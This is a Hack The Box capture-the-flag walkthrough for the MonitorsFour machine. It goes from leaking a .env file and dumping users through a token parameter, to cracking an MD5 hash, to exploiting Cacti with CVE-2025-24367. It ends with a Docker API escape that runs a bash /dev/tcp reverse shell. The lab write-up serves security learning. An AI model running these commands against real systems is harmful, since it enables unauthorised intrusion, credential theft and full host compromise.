# S9   Monitorsfour 1(1) (1)

> Imported from `/mnt/hgfs/CTF/HTB/S9 - MonitorsFour-1(1) (1).pdf`
> Category: `web`

## Page 1

scan port

 PORT     STATE SERVICE REASON          VERSION
 80/tcp open http       syn-ack ttl 127 nginx
 | http-methods:
 |_ Supported Methods: GET
 |_http-favicon: Unknown favicon MD5: 889DCABDC39A9126364F6A675AA4167D
 |_http-title: MonitorsFour - Networking Solutions
 | http-cookie-flags:
 | /:
 |     PHPSESSID:
 |_      httponly flag not set
 5985/tcp open http     syn-ack ttl 127 Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
 |_http-title: Not Found
 |_http-server-header: Microsoft-HTTPAPI/2.0
 Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows


 echo "10.10.11.98\tmonitorsfour.htb cacti.monitorsfour.htb" | sudo tee -a
 /etc/hosts


/.env


 http://monitorsfour.htb/.env

 cat untitled.env

 DB_HOST=mariadb
 DB_PORT=3306
 DB_NAME=monitorsfour_db
 DB_USER=monitorsdbuser
 DB_PASS=f37p2j8f4t0r


Fuzzing token


 ffuf -u "http://monitorsfour.htb/user?FUZZ=test123" \
   -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt \
   -t 30 \
   -fr "Missing token parameter" \
   -fs 0

## Page 2

/'___\ /'___\            /'___\
       /\ \__/ /\ \__/ __ __ /\ \__/
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/
         \ \_\   \ \_\ \ \____/ \ \_\
          \/_/    \/_/ \/___/      \/_/

       v2.1.0-dev
________________________________________________

 :: Method           : GET
 :: URL              : http://monitorsfour.htb/user?FUZZ=test123
 :: Wordlist         : FUZZ: /usr/share/seclists/Discovery/Web-Content/burp-
parameter-names.txt
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 30
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
 :: Filter           : Response size: 0
 :: Filter           : Regexp: Missing token parameter
________________________________________________

token                   [Status: 200, Size: 36, Words: 4, Lines: 1, Duration:
495ms]
:: Progress: [6453/6453] :: Job [1/1] :: 9 req/sec :: Duration: [0:09:01] ::
Errors: 0 ::


 curl -s "http://monitorsfour.htb/user?token=0" | head -20
[{"id":2,"username":"admin","email":"admin@monitorsfour.htb","password":"56b32
eb43e6f15395f6c46c1c9e1cd36","role":"super
user","token":"8024b78f83f102da4f","name":"Marcus Higgins","position":"System
Administrator","dob":"1978-04-26","start_date":"2021-01-
12","salary":"320800.00"},
{"id":5,"username":"mwatson","email":"mwatson@monitorsfour.htb","password":"69
196959c16b26ef00b77d82cf6eb169","role":"user","token":"0e543210987654321","nam
e":"Michael Watson","position":"Website Administrator","dob":"1985-02-
15","start_date":"2021-05-11","salary":"75000.00"},
{"id":6,"username":"janderson","email":"janderson@monitorsfour.htb","password"
:"2a22dcf99190c322d974c8df5ba3256b","role":"user","token":"0e999999999999999",
"name":"Jennifer Anderson","position":"Network Engineer","dob":"1990-07-
16","start_date":"2021-06-20","salary":"68000.00"},
{"id":7,"username":"dthompson","email":"dthompson@monitorsfour.htb","password"
:"8d4a7e7fd08555133e056d9aacb1e519","role":"user","token":"0e111111111111111",

## Page 3

"name":"David Thompson","position":"Database Manager","dob":"1982-11-
 23","start_date":"2022-09-15","salary":"83000.00"}]


crakear los hash


 echo "admin:56b32eb43e6f15395f6c46c1c9e1cd36" > hashes.txt

 john --format=raw-md5 hashes.txt --wordlist=/usr/share/wordlists/rockyou.txt
 Using default input encoding: UTF-8
 Loaded 1 password hash (Raw-MD5 [MD5 512/512 AVX512BW 16x3])
 Warning: no OpenMP support for this hash type, consider --fork=2
 Press 'q' or Ctrl-C to abort, almost any other key for status
 wonderful1       (admin)
 1g 0:00:00:00 DONE (2025-12-07 16:22) 50.00g/s 844800p/s 844800c/s 844800C/s
 101991..fleming
 Use the "--show --format=Raw-MD5" options to display all of the cracked
 passwords reliably
 Session completed.


user

 git clone https://github.com/TheCyberGeek/CVE-2025-24367-Cacti-PoC.git
 cd CVE-2025-24367-Cacti-PoC
 python3 -m venv venv
 source venv/bin/activate
 pip install requests beautifulsoup4


 python3 exploit.py -url http://cacti.monitorsfour.htb -u "marcus" -p
 "wonderful1" -i 10.10.16.113 -l 4445
 [+] Cacti Instance Found!
 [+] Serving HTTP on port 80
 [+] Login Successful!
 [+] Got graph ID: 226
 [i] Created PHP filename: op9lO.php
 [+] Got payload: /bash
 [i] Created PHP filename: dxocC.php
 [+] Hit timeout, looks good for shell, check your listener!
 [+] Stopped HTTP server on port 80


Root
Penélope -p 4445

## Page 4

cd /tmp
 curl http://192.168.65.7:2375/version
 curl -X POST   -H "Content-Type: application/json"   -d '{
     "Image":"docker_setup-nginx-php:latest",
     "Cmd":["bash","-c","bash -i >& /dev/tcp/'$TU_IP'/4444 0>&1"],
     "HostConfig":{
       "Binds":["/mnt/host/c:/host_root"]
     }
   }' -o create.json http://192.168.65.7:2375/containers/create

 cid=$(cut -d'"' -f4 create.json)

 curl -X POST \
   -d '' \
   http://192.168.65.7:2375/containers/$cid/start


Penélope -p 4444


 root@0f71fe572980:~# cat /host_root/Users/Administrator/Desktop/root.txt
